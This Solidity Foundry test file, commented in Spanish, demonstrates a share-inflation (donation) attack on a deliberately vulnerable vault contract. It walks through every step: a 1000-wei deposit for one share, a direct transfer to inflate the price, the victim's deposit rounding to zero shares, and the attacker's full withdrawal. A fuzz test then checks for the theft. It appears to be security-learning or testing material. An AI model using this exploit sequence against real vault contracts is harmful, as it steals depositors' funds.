// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "../src/VaultFloatingVulnerable.sol";


contract VaultFloatingVulnerableTest is Test {
    VaultFloatingVulnerable vault;
    address victima = makeAddr("victima");
    address atacante = makeAddr("atacante");

    function setUp() public {
        vault = new VaultFloatingVulnerable();
        vm.deal(victima, 10 ether);
        vm.deal(atacante, 10 ether+1000);
    }

    function test_Atacante_VaciaLaVault_conFloatingPointError() public {
        //El atacante deposita 1000 wei y recibe 1 shares
        vm.prank(atacante);
        vault.deposit{value: 1000}();
        assertEq(address(vault).balance,1000);
        assertEq(vault.shares(atacante),1);

        //El atacante inyecta dinero sin usar deposit

        vm.prank(atacante);
        (bool ok, ) = address(vault).call{value: 10 ether}("");
        require(ok);
        assertEq(address(vault).balance,10 ether+1000);

        //Una victima deposita plata y no recibe shares
        vm.prank(victima);
        vault.deposit{value: 10 ether}();
        assertEq(address(vault).balance,20 ether+1000);
        assertEq(vault.shares(victima),0);


        //El atacante retira su unica share, la cual absorbio el dinero de la victima
        vm.prank(atacante);
        vault.withdraw(1);
        assertEq(vault.shares(victima),0);
        assertEq(address(vault).balance,0 ether);
        assertEq(address(atacante).balance,20 ether+1000);



    }

    function testFuzz_Atacante_VaciaLaVault(uint256 donacionAtacante, uint256 depositoVictima) public {

    //Acotamos los posibles valores que genera el fuzzTest
    depositoVictima = bound(depositoVictima, 1 ether, 100 ether);
    donacionAtacante = bound(donacionAtacante, depositoVictima, 500 ether);
    uint256 capitalAtacante = 1000 + donacionAtacante;
    vm.deal(atacante, capitalAtacante);
    vm.deal(victima, depositoVictima);

    // Mantenemos los 1000 wei
    vm.prank(atacante);
    vault.deposit{value: 1000}();
    assertEq(vault.shares(atacante),1);

    // El atacante inyecta la donación aleatoria
    vm.prank(atacante);
    (bool ok, ) = address(vault).call{value: donacionAtacante}("");
    require(ok);

    // La víctima deposita su monto aleatorio y recibe 0 shares
    vm.prank(victima);
    vault.deposit{value: depositoVictima}();

    // El atacante retira su 1 share y se lleva todo el dinero
    vm.prank(atacante);
    vault.withdraw(1);
    // El atacante nunca debería terminar con más dinero del que invirtió.
    assertLe(address(atacante).balance, capitalAtacante, "Vulnerabilidad detectada: el atacante robo fondos");
}
}